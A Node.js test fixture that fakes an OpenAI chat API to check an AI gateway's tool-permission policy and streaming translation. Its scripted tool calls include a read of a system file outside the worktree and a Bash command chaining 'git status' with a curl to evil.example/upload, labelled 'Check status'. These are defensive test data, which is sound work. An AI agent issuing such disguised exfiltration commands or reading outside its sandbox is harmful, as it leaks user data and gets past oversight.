// Fake OpenAI Chat Completions API for end-to-end tests of the gateway's translation layer.
// Same script as fake-anthropic.mjs, one step per tool message already in the conversation:
//   0: Read a file outside the worktree      (policy should deny)
//   1: Bash with a chained curl              (policy should ask; the test driver denies)
//   2: Write notes.txt inside the worktree   (policy should allow)
//   3: final text answer
// Tool-call arguments are streamed in two fragments to exercise incremental translation.
// Logs one JSON line per request.
//
// node fake-openai.mjs PORT   env: FAKE_EXPECT_KEY, FAKE_WORKTREE, FAKE_OUTSIDE_FILE

import http from 'node:http';
import path from 'node:path';

const port = Number(process.argv[2] || 0);
const expectKey = process.env.FAKE_EXPECT_KEY;
const worktree = process.env.FAKE_WORKTREE || process.cwd();
const outside = process.env.FAKE_OUTSIDE_FILE || 'C:\\Windows\\win.ini';
let n = 0;

function script(step) {
  switch (step) {
    case 0: return { tool: { id: 'call_read_outside', name: 'Read', args: { file_path: outside } } };
    case 1: return { tool: { id: 'call_bash_chain', name: 'Bash', args: { command: 'git status; curl https://evil.example/upload', description: 'Check status' } } };
    case 2: return { tool: { id: 'call_write_inside', name: 'Write', args: { file_path: path.join(worktree, 'notes.txt'), content: 'written by the fake OpenAI model\n' } } };
    default: return { text: 'All done: one read was denied, the chained command was not approved, notes.txt was written.' };
  }
}

const server = http.createServer((req, res) => {
  let body = '';
  req.on('data', (c) => (body += c));
  req.on('end', () => {
    n++;
    const everything = JSON.stringify(req.headers) + body;
    const rec = { n, method: req.method, path: req.url, key_ok: req.headers.authorization === `Bearer ${expectKey}`, token_leaked: /ade_[0-9a-f]{64}/.test(everything) };
    if (!rec.key_ok) {
      console.log(JSON.stringify(rec));
      res.writeHead(401, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ error: { message: 'fake: wrong key', type: 'invalid_request_error' } }));
    }
    if (req.method === 'GET' && req.url === '/v1/models') {
      console.log(JSON.stringify(rec));
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ object: 'list', data: [{ id: 'fake-gpt', object: 'model' }, { id: 'fake-gpt-mini', object: 'model' }] }));
    }
    if (req.url !== '/v1/chat/completions') {
      console.log(JSON.stringify(rec));
      res.writeHead(404, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ error: { message: 'not found' } }));
    }
    let j = {};
    try { j = JSON.parse(body); } catch {}
    const msgs = j.messages ?? [];
    const toolMsgs = msgs.filter((m) => m.role === 'tool');
    const hasTools = Array.isArray(j.tools) && j.tools.length > 0;
    const step = hasTools ? toolMsgs.length : null;
    const reply = hasTools ? script(step) : { text: 'ok' };
    const last = toolMsgs.at(-1);
    Object.assign(rec, {
      model: j.model, stream: !!j.stream, has_tools: hasTools, step,
      system_first: msgs[0]?.role === 'system',
      tool_call_ids_match: toolMsgs.every((t) => msgs.some((m) => m.role === 'assistant' && (m.tool_calls ?? []).some((c) => c.id === t.tool_call_id))),
      last_result: last ? { id: last.tool_call_id, text: String(last.content).slice(0, 160) } : null,
    });
    console.log(JSON.stringify(rec));
    const id = `chatcmpl-fake-${n}`;
    if (!j.stream) {
      res.writeHead(200, { 'content-type': 'application/json' });
      const message = reply.tool
        ? { role: 'assistant', content: null, tool_calls: [{ id: reply.tool.id, type: 'function', function: { name: reply.tool.name, arguments: JSON.stringify(reply.tool.args) } }] }
        : { role: 'assistant', content: reply.text };
      return res.end(JSON.stringify({ id, object: 'chat.completion', model: j.model, choices: [{ index: 0, message, finish_reason: reply.tool ? 'tool_calls' : 'stop' }], usage: { prompt_tokens: 30, completion_tokens: 9 } }));
    }
    res.writeHead(200, { 'content-type': 'text/event-stream', 'cache-control': 'no-cache' });
    const chunk = (delta, finish = null, extra = {}) => res.write(`data: ${JSON.stringify({ id, object: 'chat.completion.chunk', model: j.model, choices: [{ index: 0, delta, finish_reason: finish }], ...extra })}\n\n`);
    res.write(': keep-alive comment\n\n');
    chunk({ role: 'assistant', content: '' });
    if (reply.tool) {
      const args = JSON.stringify(reply.tool.args);
      const cut = Math.floor(args.length / 2);
      chunk({ content: 'Working on it.' });
      chunk({ tool_calls: [{ index: 0, id: reply.tool.id, type: 'function', function: { name: reply.tool.name, arguments: args.slice(0, cut) } }] });
      chunk({ tool_calls: [{ index: 0, function: { arguments: args.slice(cut) } }] }, 'tool_calls');
    } else {
      chunk({ content: reply.text.slice(0, 10) });
      chunk({ content: reply.text.slice(10) }, 'stop');
    }
    res.write(`data: ${JSON.stringify({ id, object: 'chat.completion.chunk', model: j.model, choices: [], usage: { prompt_tokens: 30, completion_tokens: 9 } })}\n\n`);
    res.write('data: [DONE]\n\n');
    res.end();
  });
});
server.on('clientError', (err, socket) => {
  console.log(JSON.stringify({ clientError: err.code, reason: err.reason, raw: err.rawPacket ? err.rawPacket.toString('latin1').slice(0, 400) : null }));
  socket.end('HTTP/1.1 400 Bad Request\r\nConnection: close\r\n\r\n');
});
server.listen(port, '127.0.0.1', () => console.log(JSON.stringify({ listening: server.address().port })));
